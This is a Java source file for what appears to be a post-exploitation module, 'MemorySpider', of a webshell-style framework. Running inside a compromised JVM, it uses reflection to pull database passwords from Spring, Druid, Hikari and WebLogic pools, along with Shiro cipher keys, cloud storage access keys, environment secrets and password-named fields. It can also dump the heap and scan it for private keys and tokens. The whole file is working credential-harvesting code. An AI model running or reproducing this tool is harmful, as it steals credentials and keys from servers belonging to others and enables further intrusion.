package zq7kx.modules;

import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Map;

/**
 * ws-next runtime module: JVM memory credential inspection (fast scan: Spring / Druid / Hikari /
 * SpringBoot property sources / Shiro key / OSS / auth field-name / environment secrets) plus
 * heap statistics.
 */
public class MemorySpider {

    private static final String[] SENSITIVE_KEY_PATTERNS = new String[] {
        "password", "passwd", "pwd", "secret", "token", "accesskey", "access_key",
        "secretkey", "secret_key", "jdbc:", "datasource", "connectionstring", "redis", "mongodb"
    };
    private static final String[] PRIMARY_FIELD_KEYWORDS = new String[] {
        "password", "passwd", "pwd", "secret", "token", "accesskey", "secretkey"
    };
    private static final String[] SECONDARY_FIELD_KEYWORDS = new String[] {
        "username", "user", "account", "host", "url", "jdbc"
    };

    public Object scan(Map args) {
        long started = System.currentTimeMillis();
        String mode = str(args.get("mode"), "fast");
        String scope = str(args.get("scope"), "");
        String keywordsRaw = str(args.get("keywords"), "");
        if (keywordsRaw.length() == 0) {
            keywordsRaw = str(args.get("pattern"), "");
        }
        boolean heapDumpScan = "heap".equalsIgnoreCase(scope)
                || "heap".equalsIgnoreCase(mode)
                || "fullheap".equalsIgnoreCase(mode)
                || "heapdump".equalsIgnoreCase(mode)
                || Boolean.parseBoolean(String.valueOf(args.get("heapDump")));
        List<Object> categories = new ArrayList<Object>();
        List<Object> strings = new ArrayList<Object>();
        String error = "";
        try {
            String[] keywords = parseKeywords(keywordsRaw);
            extractSpringDataSource(categories);
            extractDruidDataSource(categories);
            extractHikariDataSource(categories);
            extractWeblogicDataSource(categories);
            extractSpringPropertySources(categories);
            extractShiroKey(categories);
            extractOssCredentials(categories);
            extractAuthInfo(categories);
            extractEnvSecrets(categories, keywords);
            extractUserPassByFieldName(categories);
            if (keywords.length > 0) {
                scanSystemProperties(keywords, strings);
            }
            if ("full".equalsIgnoreCase(mode) || heapDumpScan) {
                extractHeapStats(categories);
            }
            if (heapDumpScan) {
                extractHeapDumpSecrets(categories, keywordsRaw, args);
            }
        } catch (Throwable t) {
            error = t.getClass().getSimpleName() + ": " + t.getMessage();
        }
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("success", Boolean.TRUE);
        out.put("mode", mode);
        out.put("categories", categories);
        out.put("strings", strings);
        out.put("totalFound", Integer.valueOf(countItems(categories) + strings.size()));
        out.put("error", error);
        out.put("scanDurationMs", Long.valueOf(System.currentTimeMillis() - started));
        out.put("note", heapDumpScan
                ? "JVM in-process scan + heap dump (hprof) string scan"
                : "JVM in-process scan; set scope=heap (or mode=heap) for full heap dump scan");
        return out;
    }

    public Object info(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("success", Boolean.TRUE);
        out.put("module", "memoryspider");
        out.put("typeName", "MemorySpider");
        out.put("supported", Boolean.TRUE);
        out.put("methods", new String[] {"scan", "info", "list"});
        out.put("modes", new String[] {"fast", "full"});
        out.put("description", "JVM in-process credential scan: Spring/Druid/Hikari/Shiro/OSS/env/field-name");
        return out;
    }

    public Object list(Map args) {
        return info(args);
    }

    // ------------------------------------------------------------------
    // Extractors
    // ------------------------------------------------------------------

    private static void extractSpringDataSource(List<Object> categories) {
        List<Object> items = new ArrayList<Object>();
        extractNamedFields(
            new String[] {
                "org.springframework.boot.autoconfigure.jdbc.DataSourceProperties",
                "org.springframework.boot.jdbc.DataSourceProperties"
            },
            new String[] {"url", "username", "password", "driverClassName"},
            items);
        addCategory(categories, "SpringDataSource", items);
    }

    private static void extractDruidDataSource(List<Object> categories) {
        List<Object> items = new ArrayList<Object>();
        extractNamedFields(
            new String[] {
                "com.alibaba.druid.pool.DruidDataSource",
                "com.alibaba.druid.spring.boot.autoconfigure.DruidDataSourceWrapper"
            },
            new String[] {"url", "username", "password", "driverClassName"},
            items);
        addCategory(categories, "DruidDataSource", items);
    }

    private static void extractHikariDataSource(List<Object> categories) {
        List<Object> items = new ArrayList<Object>();
        extractNamedFields(
            new String[] {
                "com.zaxxer.hikari.HikariDataSource",
                "com.zaxxer.hikari.HikariConfig"
            },
            new String[] {"jdbcUrl", "username", "password", "dataSourceClassName"},
            items);
        addCategory(categories, "HikariCP", items);
    }

    private static void extractWeblogicDataSource(List<Object> categories) {
        List<Object> items = new ArrayList<Object>();
        try {
            Class<?> cls = findClass("weblogic.jdbc.common.internal.DataSourceConnectionPoolConfig");
            if (cls != null) {
                Object inst = findSingletonInstance(cls);
                if (inst != null) {
                    addFieldIfPresent(items, inst, "url", "url");
                    addFieldIfPresent(items, inst, "user", "username");
                    addFieldIfPresent(items, inst, "password", "password");
                }
            }
        } catch (Throwable ignore) {
        }
        addCategory(categories, "WeblogicDataSource", items);
    }

    private static void extractSpringPropertySources(List<Object> categories) {
        List<Object> items = new ArrayList<Object>();
        try {
            Object ctx = findSpringContext();
            if (ctx != null) {
                Class<?> envCls = findClass("org.springframework.core.env.Environment");
                Object env = invokeMethod(ctx, "getEnvironment");
                if (env != null && envCls != null) {
                    Class<?> psCls = findClass("org.springframework.core.env.PropertySource");
                    if (psCls != null) {
                        iteratePropertySources(env, envCls, psCls, items);
                    }
                }
                Map<?, ?> envMap = (Map<?, ?>) invokeMethod(ctx, "getBeansOfType", findClass("org.springframework.core.env.PropertySourcesPropertyResolver"));
                if (envMap != null) {
                    for (Object bean : envMap.values()) {
                        collectPropertySourcesBean(bean, items);
                    }
                }
            }
        } catch (Throwable ignore) {
        }
        addCategory(categories, "SpringPropertySources", items);
    }

    private static void iteratePropertySources(Object env, Class<?> envCls, Class<?> psCls, List<Object> items) {
        try {
            Method m = envCls.getMethod("getPropertySources");
            Object ps = m.invoke(env);
            if (ps instanceof Iterable) {
                for (Object src : (Iterable<?>) ps) {
                    readPropertySource(src, items);
                }
            }
        } catch (Throwable ignore) {
        }
    }

    private static void collectPropertySourcesBean(Object bean, List<Object> items) {
        try {
            for (Class<?> c = bean.getClass(); c != null && c != Object.class; c = c.getSuperclass()) {
                Field[] fields = c.getDeclaredFields();
                for (int i = 0; i < fields.length; i++) {
                    fields[i].setAccessible(true);
                    Object v = fields[i].get(bean);
                    if (v instanceof Iterable) {
                        for (Object src : (Iterable<?>) v) {
                            readPropertySource(src, items);
                        }
                    }
                }
            }
        } catch (Throwable ignore) {
        }
    }

    private static void readPropertySource(Object src, List<Object> items) {
        if (src == null) {
            return;
        }
        try {
            Object name = invokeMethod(src, "getName");
            Object source = invokeMethod(src, "getSource");
            if (source instanceof Map) {
                for (Map.Entry<?, ?> e : ((Map<?, ?>) source).entrySet()) {
                    String k = String.valueOf(e.getKey()).toLowerCase();
                    String v = safeToString(e.getValue());
                    if (v.length() == 0 || v.length() > 2048) {
                        continue;
                    }
                    if (isSensitiveKey(k)) {
                        items.add(makeItem((name == null ? "" : name + ".") + e.getKey(), v));
                    }
                }
            }
        } catch (Throwable ignore) {
        }
    }

    private static void extractShiroKey(List<Object> categories) {
        List<Object> items = new ArrayList<Object>();
        try {
            Class<?> cls = findClass("org.apache.shiro.mgt.AbstractRememberMeManager");
            if (cls != null) {
                Object inst = findSingletonInstance(cls);
                if (inst != null) {
                    Object key = readField(inst, "encryptionCipherKey");
                    if (key instanceof byte[]) {
                        items.add(makeItem("encryptionCipherKey", zq7kx.Wb64.encodeToString((byte[]) key)));
                    }
                    Object dkey = readField(inst, "decryptionCipherKey");
                    if (dkey instanceof byte[]) {
                        items.add(makeItem("decryptionCipherKey", zq7kx.Wb64.encodeToString((byte[]) dkey)));
                    }
                }
            }
        } catch (Throwable ignore) {
        }
        addCategory(categories, "ShiroKey", items);
    }

    private static void extractOssCredentials(List<Object> categories) {
        List<Object> items = new ArrayList<Object>();
        try {
            String[] classNames = new String[] {
                "com.aliyun.oss.OSSClient", "com.aliyun.oss.OSSClientBuilder",
                "com.qcloud.cos.COSClient", "com.qiniu.storage.UploadManager"
            };
            for (int i = 0; i < classNames.length; i++) {
                Class<?> cls = findClass(classNames[i]);
                if (cls == null) {
                    continue;
                }
                Object inst = findSingletonInstance(cls);
                if (inst == null) {
                    continue;
                }
                addFieldIfPresent(items, inst, "accessKeyId", "accessKeyId");
                addFieldIfPresent(items, inst, "accessKeySecret", "accessKeySecret");
                addFieldIfPresent(items, inst, "endpoint", "endpoint");
                addFieldIfPresent(items, inst, "bucketName", "bucketName");
            }
        } catch (Throwable ignore) {
        }
        addCategory(categories, "OssCredentials", items);
    }

    private static void extractAuthInfo(List<Object> categories) {
        List<Object> items = new ArrayList<Object>();
        try {
            Map<String, Object> ctx = findSpringBeans();
            if (ctx != null) {
                for (Object bean : ctx.values()) {
                    extractMapFields(bean, items);
                }
            }
        } catch (Throwable ignore) {
        }
        addCategory(categories, "AuthInfo", items);
    }

    private static void extractMapFields(Object bean, List<Object> items) {
        if (bean == null) {
            return;
        }
        try {
            for (Class<?> c = bean.getClass(); c != null && c != Object.class; c = c.getSuperclass()) {
                Field[] fields = c.getDeclaredFields();
                for (int i = 0; i < fields.length; i++) {
                    fields[i].setAccessible(true);
                    String fname = fields[i].getName().toLowerCase();
                    if (!isSensitiveKey(fname)) {
                        continue;
                    }
                    try {
                        Object v = fields[i].get(bean);
                        String s = safeToString(v);
                        if (s.length() > 0 && s.length() < 2048 && !"null".equals(s)) {
                            items.add(makeItem(fields[i].getName(), s));
                        }
                    } catch (Throwable ignore) {
                    }
                }
            }
        } catch (Throwable ignore) {
        }
    }

    private static void extractEnvSecrets(List<Object> categories, String[] keywords) {
        List<Object> items = new ArrayList<Object>();
        try {
            Map<String, String> env = System.getenv();
            for (Map.Entry<String, String> e : env.entrySet()) {
                String k = e.getKey().toLowerCase();
                boolean hit = keywords.length > 0 ? matchesKeyword(k, keywords) : isSensitiveKey(k);
                if (hit) {
                    String v = e.getValue();
                    if (v != null && v.length() > 0 && v.length() < 4096 && !"null".equals(v)) {
                        items.add(makeItem(e.getKey(), v));
                    }
                }
            }
        } catch (Throwable ignore) {
        }
        addCategory(categories, "EnvSecrets", items);
    }

    private static void scanSystemProperties(String[] keywords, List<Object> strings) {
        try {
            for (Map.Entry<Object, Object> e : System.getProperties().entrySet()) {
                String k = String.valueOf(e.getKey()).toLowerCase();
                if (matchesKeyword(k, keywords)) {
                    String v = String.valueOf(e.getValue());
                    if (v.length() > 0 && v.length() < 4096) {
                        strings.add(makeItem(String.valueOf(e.getKey()), v));
                    }
                }
            }
        } catch (Throwable ignore) {
        }
    }

    private static void extractUserPassByFieldName(List<Object> categories) {
        List<Object> items = new ArrayList<Object>();
        try {
            List<Class<?>> classes = getAllLoadedClasses();
            for (int i = 0; i < classes.size(); i++) {
                Class<?> cls = classes.get(i);
                String name = cls.getName();
                if (name.startsWith("java.") || name.startsWith("javax.") || name.startsWith("sun.")
                        || name.startsWith("jdk.") || name.startsWith("com.sun.") || name.startsWith("zq7kx.")) {
                    continue;
                }
                List<Field> primary = findFieldsByKeywords(cls, PRIMARY_FIELD_KEYWORDS);
                if (primary.isEmpty()) {
                    continue;
                }
                List<Field> secondary = findFieldsByKeywords(cls, SECONDARY_FIELD_KEYWORDS);
                List<Field> all = new ArrayList<Field>(primary);
                all.addAll(secondary);
                List<Object> instances = findInstances(cls);
                for (int j = 0; j < instances.size(); j++) {
                    Object inst = instances.get(j);
                    List<Object> row = new ArrayList<Object>();
                    for (int k = 0; k < all.size(); k++) {
                        Field f = all.get(k);
                        try {
                            f.setAccessible(true);
                            Object v = f.get(inst);
                            String s = safeToString(v);
                            if (s.length() > 0 && s.length() < 2048 && !"null".equals(s)) {
                                row.add(makeItem(f.getName(), s));
                            }
                        } catch (Throwable ignore) {
                        }
                    }
                    if (!row.isEmpty()) {
                        row.add(0, makeItem("_class", name));
                        items.addAll(row);
                    }
                }
            }
        } catch (Throwable ignore) {
        }
        addCategory(categories, "UserPassSearcher", items);
    }

    private static boolean boolArg(Map args, String key, boolean def) {
        Object v = args == null ? null : args.get(key);
        if (v == null) {
            return def;
        }
        return Boolean.parseBoolean(String.valueOf(v));
    }

    private static int intArg(Map args, String key, int def) {
        Object v = args == null ? null : args.get(key);
        if (v == null) {
            return def;
        }
        try {
            return Integer.parseInt(String.valueOf(v).trim());
        } catch (Throwable ignore) {
            return def;
        }
    }

    private static boolean dumpHeapFile(java.io.File out, boolean live) throws Exception {
        javax.management.MBeanServer server = java.lang.management.ManagementFactory.getPlatformMBeanServer();
        javax.management.ObjectName name = new javax.management.ObjectName("com.sun.management:type=HotSpotDiagnostic");
        server.invoke(name, "dumpHeap", new Object[] {out.getAbsolutePath(), Boolean.valueOf(live)},
                new String[] {"java.lang.String", "boolean"});
        return out.isFile() && out.length() > 0;
    }

    private static void extractHeapDumpSecrets(List<Object> categories, String keywordsRaw, Map args) {
        List<Object> items = new ArrayList<Object>();
        java.io.File tmp = null;
        try {
            boolean live = boolArg(args, "live", false);
            int maxMb = intArg(args, "maxMb", 512);
            if (maxMb <= 0) {
                maxMb = 512;
            }
            tmp = java.io.File.createTempFile("zq7kx_heap_", ".hprof");
            final java.io.File dump = tmp;
            // HotSpotDiagnosticMXBean.dumpHeap requires the file not to exist yet.
            if (!dump.delete()) {
                // best effort; dumpHeap may still overwrite on some JDKs
            }
            dumpHeapFile(dump, live);
            if (!dump.isFile()) {
                items.add(makeItem("heapDump", "dumpHeap did not produce a file"));
                addCategory(categories, "HeapDumpSecrets", items);
                return;
            }
            long size = dump.length();
            long maxBytes = (long) maxMb * 1024L * 1024L;
            long scanBytes = Math.min(size, maxBytes);
            String userPattern = keywordsRaw == null ? "" : keywordsRaw.trim();
            String regex = userPattern.length() > 0
                    ? userPattern
                    : "(?i)(password|passwd|pwd|secret|token|access[_-]?key|secret[_-]?key|jdbc:|redis://|mongodb://|BEGIN [A-Z ]*PRIVATE KEY|authorization:|api[_-]?key)";
            java.util.regex.Pattern pat;
            try {
                pat = java.util.regex.Pattern.compile(regex);
            } catch (Throwable bad) {
                pat = java.util.regex.Pattern.compile("(?i)(password|passwd|pwd|secret|token|accesskey|secretkey|jdbc:|private key)");
            }
            java.util.Set<String> seen = new java.util.LinkedHashSet<String>();
            java.io.FileInputStream fis = new java.io.FileInputStream(dump);
            try {
                byte[] buf = new byte[65536];
                java.io.ByteArrayOutputStream run = new java.io.ByteArrayOutputStream(512);
                long remaining = scanBytes;
                long scanned = 0;
                boolean truncatedChars = false;
                while (remaining > 0 && items.size() < 300) {
                    int want = (int) Math.min(buf.length, remaining);
                    int n = fis.read(buf, 0, want);
                    if (n <= 0) {
                        break;
                    }
                    remaining -= n;
                    scanned += n;
                    for (int i = 0; i < n && items.size() < 300; i++) {
                        int b = buf[i] & 0xff;
                        boolean printable = b >= 32 && b <= 126;
                        if (printable) {
                            if (run.size() < 600) {
                                run.write(b);
                            } else {
                                truncatedChars = true;
                            }
                        } else {
                            if (run.size() >= 6) {
                                String s = new String(run.toByteArray(), "ISO-8859-1").trim();
                                if (seen.add(s) && pat.matcher(s).find()) {
                                    if (s.length() > 400) {
                                        s = s.substring(0, 400) + "...";
                                    }
                                    items.add(makeItem("heap#" + items.size(), s));
                                }
                            }
                            run.reset();
                            truncatedChars = false;
                        }
                    }
                }
                if (run.size() >= 6 && items.size() < 300) {
                    String s = new String(run.toByteArray(), "ISO-8859-1").trim();
                    if (seen.add(s) && pat.matcher(s).find()) {
                        if (s.length() > 400) {
                            s = s.substring(0, 400) + "...";
                        }
                        items.add(makeItem("heap#" + items.size(), s));
                    }
                }
                if (items.isEmpty()) {
                    items.add(makeItem("heapDump", "scanned " + scanned + " / " + size + " bytes, no matches"));
                }
                addCategory(categories, "HeapDumpSecrets", items);
            } finally {
                try {
                    fis.close();
                } catch (Throwable ignore) {
                }
            }
        } catch (Throwable t) {
            items.add(makeItem("heapDumpError", t.getClass().getSimpleName() + ": " + t.getMessage()));
            addCategory(categories, "HeapDumpSecrets", items);
        } finally {
            if (tmp != null) {
                try {
                    tmp.delete();
                } catch (Throwable ignore) {
                }
            }
        }
    }

    private static void extractHeapStats(List<Object> categories) {
        List<Object> items = new ArrayList<Object>();
        try {
            java.lang.management.MemoryMXBean mem = java.lang.management.ManagementFactory.getMemoryMXBean();
            items.add(makeItem("heap.used", String.valueOf(mem.getHeapMemoryUsage().getUsed())));
            items.add(makeItem("heap.committed", String.valueOf(mem.getHeapMemoryUsage().getCommitted())));
            items.add(makeItem("heap.max", String.valueOf(mem.getHeapMemoryUsage().getMax())));
            java.lang.management.RuntimeMXBean rt = java.lang.management.ManagementFactory.getRuntimeMXBean();
            items.add(makeItem("classpath", rt.getClassPath()));
            items.add(makeItem("inputArgs", String.valueOf(rt.getInputArguments())));
        } catch (Throwable ignore) {
        }
        addCategory(categories, "HeapStats", items);
    }

    // ------------------------------------------------------------------
    // Reflection helpers
    // ------------------------------------------------------------------

    private static void extractNamedFields(String[] classNames, String[] fieldNames, List<Object> items) {
        try {
            Map<String, Object> beans = findSpringBeans();
            for (int i = 0; i < classNames.length; i++) {
                Class<?> cls = findClass(classNames[i]);
                if (cls == null) {
                    continue;
                }
                if (beans != null) {
                    Object matched = invokeMethod(beans, "getBeansOfType", cls);
                    if (matched instanceof Map && !((Map<?, ?>) matched).isEmpty()) {
                        for (Object bean : ((Map<?, ?>) matched).values()) {
                            extractFieldValues(bean, fieldNames, items);
                        }
                        if (!items.isEmpty()) {
                            return;
                        }
                    }
                }
                Object inst = findSingletonInstance(cls);
                if (inst != null) {
                    extractFieldValues(inst, fieldNames, items);
                    if (!items.isEmpty()) {
                        return;
                    }
                }
            }
        } catch (Throwable ignore) {
        }
    }

    private static void extractFieldValues(Object obj, String[] fieldNames, List<Object> items) {
        for (int i = 0; i < fieldNames.length; i++) {
            try {
                String v = readDeepField(obj, fieldNames[i]);
                if (v != null && v.length() > 0 && !"null".equals(v)) {
                    items.add(makeItem(fieldNames[i], v));
                }
            } catch (Throwable ignore) {
            }
        }
    }

    private static void addFieldIfPresent(List<Object> items, Object obj, String label, String fieldName) {
        try {
            String v = readDeepField(obj, fieldName);
            if (v != null && v.length() > 0 && !"null".equals(v)) {
                items.add(makeItem(label, v));
            }
        } catch (Throwable ignore) {
        }
    }

    private static String readDeepField(Object obj, String path) {
        Object cur = obj;
        String[] parts = path.split("\\.");
        for (int i = 0; i < parts.length; i++) {
            cur = readField(cur, parts[i]);
            if (cur == null) {
                return null;
            }
        }
        return safeToString(cur);
    }

    private static Object readField(Object obj, String name) {
        if (obj == null) {
            return null;
        }
        try {
            for (Class<?> c = obj.getClass(); c != null && c != Object.class; c = c.getSuperclass()) {
                try {
                    Field f = c.getDeclaredField(name);
                    f.setAccessible(true);
                    return f.get(obj);
                } catch (NoSuchFieldException ignore) {
                }
            }
            String getter = "get" + Character.toUpperCase(name.charAt(0)) + name.substring(1);
            try {
                Method m = obj.getClass().getMethod(getter);
                return m.invoke(obj);
            } catch (Throwable ignore) {
            }
            for (Class<?> c = obj.getClass(); c != null && c != Object.class; c = c.getSuperclass()) {
                try {
                    Field f = c.getDeclaredField(name);
                    f.setAccessible(true);
                    return f.get(obj);
                } catch (Throwable ignore) {
                }
            }
        } catch (Throwable ignore) {
        }
        return null;
    }

    private static Object findSingletonInstance(Class<?> cls) {
        try {
            Object inst = readField(cls, "INSTANCE");
            if (inst != null && cls.isInstance(inst)) {
                return inst;
            }
        } catch (Throwable ignore) {
        }
        try {
            Field[] fields = cls.getDeclaredFields();
            for (int i = 0; i < fields.length; i++) {
                if (!Modifier.isStatic(fields[i].getModifiers())) {
                    continue;
                }
                try {
                    fields[i].setAccessible(true);
                    Object v = fields[i].get(null);
                    if (v != null && cls.isInstance(v)) {
                        return v;
                    }
                } catch (Throwable ignore) {
                }
            }
        } catch (Throwable ignore) {
        }
        return null;
    }

    private static Map<String, Object> findSpringBeans() {
        Object ctx = findSpringContext();
        if (ctx != null) {
            return ctx instanceof Map ? castMap((Map<?, ?>) ctx) : null;
        }
        return null;
    }

    private static Object findSpringContext() {
        try {
            Class<?> cls = findClass("org.springframework.web.context.ContextLoader");
            if (cls != null) {
                Object ctx = cls.getMethod("getCurrentWebApplicationContext").invoke(null);
                if (ctx != null) {
                    return ctx;
                }
            }
        } catch (Throwable ignore) {
        }
        try {
            Class<?> cls = findClass("org.springframework.context.support.LiveBeansView");
            if (cls != null) {
                Field f = cls.getDeclaredField("applicationContexts");
                f.setAccessible(true);
                Object v = f.get(null);
                if (v instanceof Iterable) {
                    java.util.Iterator<?> it = ((Iterable<?>) v).iterator();
                    if (it.hasNext()) {
                        return it.next();
                    }
                }
            }
        } catch (Throwable ignore) {
        }
        return null;
    }

    private static Object invokeMethod(Object target, String name, Object... args) {
        if (target == null) {
            return null;
        }
        try {
            Class<?>[] pt = new Class<?>[args.length];
            for (int i = 0; i < args.length; i++) {
                pt[i] = args[i] == null ? Object.class : args[i].getClass();
            }
            Method m = target.getClass().getMethod(name, pt);
            return m.invoke(target, args);
        } catch (Throwable ignore) {
            return null;
        }
    }

    private static List<Class<?>> getAllLoadedClasses() {
        List<Class<?>> out = new ArrayList<Class<?>>();
        try {
            ClassLoader cl = Thread.currentThread().getContextClassLoader();
            if (cl == null) {
                cl = MemorySpider.class.getClassLoader();
            }
            for (ClassLoader cur = cl; cur != null; cur = cur.getParent()) {
                try {
                    Field f = ClassLoader.class.getDeclaredField("classes");
                    f.setAccessible(true);
                    Object v = f.get(cur);
                    if (v instanceof java.util.Collection) {
                        for (Object o : (java.util.Collection<?>) v) {
                            if (o instanceof Class) {
                                out.add((Class<?>) o);
                            }
                        }
                    }
                } catch (Throwable ignore) {
                }
            }
        } catch (Throwable ignore) {
        }
        return out;
    }

    private static List<Field> findFieldsByKeywords(Class<?> cls, String[] keywords) {
        List<Field> out = new ArrayList<Field>();
        for (Class<?> c = cls; c != null && c != Object.class; c = c.getSuperclass()) {
            try {
                Field[] fields = c.getDeclaredFields();
                for (int i = 0; i < fields.length; i++) {
                    if (Modifier.isStatic(fields[i].getModifiers())) {
                        continue;
                    }
                    String n = fields[i].getName().toLowerCase();
                    for (int j = 0; j < keywords.length; j++) {
                        if (n.indexOf(keywords[j]) >= 0) {
                            out.add(fields[i]);
                            break;
                        }
                    }
                }
            } catch (Throwable ignore) {
            }
        }
        return out;
    }

    private static List<Object> findInstances(Class<?> cls) {
        List<Object> out = new ArrayList<Object>();
        try {
            Map<String, Object> beans = findSpringBeans();
            if (beans != null) {
                Object matched = invokeMethod(beans, "getBeansOfType", cls);
                if (matched instanceof Map && !((Map<?, ?>) matched).isEmpty()) {
                    out.addAll(((Map<?, ?>) matched).values());
                    return out;
                }
            }
            Field[] fields = cls.getDeclaredFields();
            for (int i = 0; i < fields.length; i++) {
                if (!Modifier.isStatic(fields[i].getModifiers())) {
                    continue;
                }
                try {
                    fields[i].setAccessible(true);
                    Object v = fields[i].get(null);
                    if (v != null && cls.isInstance(v)) {
                        out.add(v);
                    }
                } catch (Throwable ignore) {
                }
            }
        } catch (Throwable ignore) {
        }
        return out;
    }

    private static Class<?> findClass(String name) {
        try {
            ClassLoader cl = Thread.currentThread().getContextClassLoader();
            if (cl != null) {
                return cl.loadClass(name);
            }
        } catch (Throwable ignore) {
        }
        try {
            return Class.forName(name);
        } catch (Throwable ignore) {
            return null;
        }
    }

    private static boolean isSensitiveKey(String key) {
        String k = key.toLowerCase();
        for (int i = 0; i < SENSITIVE_KEY_PATTERNS.length; i++) {
            if (k.indexOf(SENSITIVE_KEY_PATTERNS[i]) >= 0) {
                return true;
            }
        }
        return false;
    }

    private static boolean matchesKeyword(String key, String[] keywords) {
        for (int i = 0; i < keywords.length; i++) {
            if (key.indexOf(keywords[i]) >= 0) {
                return true;
            }
        }
        return false;
    }

    private static String[] parseKeywords(String raw) {
        if (raw == null || raw.trim().length() == 0) {
            return new String[0];
        }
        String[] parts = raw.split(",");
        List<String> out = new ArrayList<String>();
        for (int i = 0; i < parts.length; i++) {
            String p = parts[i].trim().toLowerCase();
            if (p.length() > 0) {
                out.add(p);
            }
        }
        return out.toArray(new String[0]);
    }

    private static void addCategory(List<Object> categories, String name, List<Object> items) {
        if (items.isEmpty()) {
            return;
        }
        Map<String, Object> cat = new LinkedHashMap<String, Object>();
        cat.put("name", name);
        cat.put("items", items);
        categories.add(cat);
    }

    private static Map<String, Object> makeItem(String key, String value) {
        Map<String, Object> m = new LinkedHashMap<String, Object>();
        m.put("key", key);
        m.put("value", value);
        return m;
    }

    private static int countItems(List<Object> categories) {
        int n = 0;
        for (int i = 0; i < categories.size(); i++) {
            Object cat = categories.get(i);
            if (cat instanceof Map) {
                Object items = ((Map<?, ?>) cat).get("items");
                if (items instanceof List) {
                    n += ((List<?>) items).size();
                }
            }
        }
        return n;
    }

    private static String safeToString(Object v) {
        if (v == null) {
            return "";
        }
        if (v instanceof byte[]) {
            return new String((byte[]) v);
        }
        String s = String.valueOf(v);
        return s == null ? "" : s;
    }

    private static String str(Object v, String fallback) {
        if (v == null) {
            return fallback;
        }
        String s = String.valueOf(v).trim();
        return s.length() == 0 ? fallback : s;
    }

    @SuppressWarnings("unchecked")
    private static Map<String, Object> castMap(Map<?, ?> m) {
        return (Map<String, Object>) m;
    }

    public Object read(Map args) {
        return unsupported();
    }

    public Object write(Map args) {
        return unsupported();
    }

    private static Map<String, Object> unsupported() {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("success", Boolean.FALSE);
        out.put("error", "native memory read/write is not supported in zq7kx JVM runtime");
        return out;
    }
}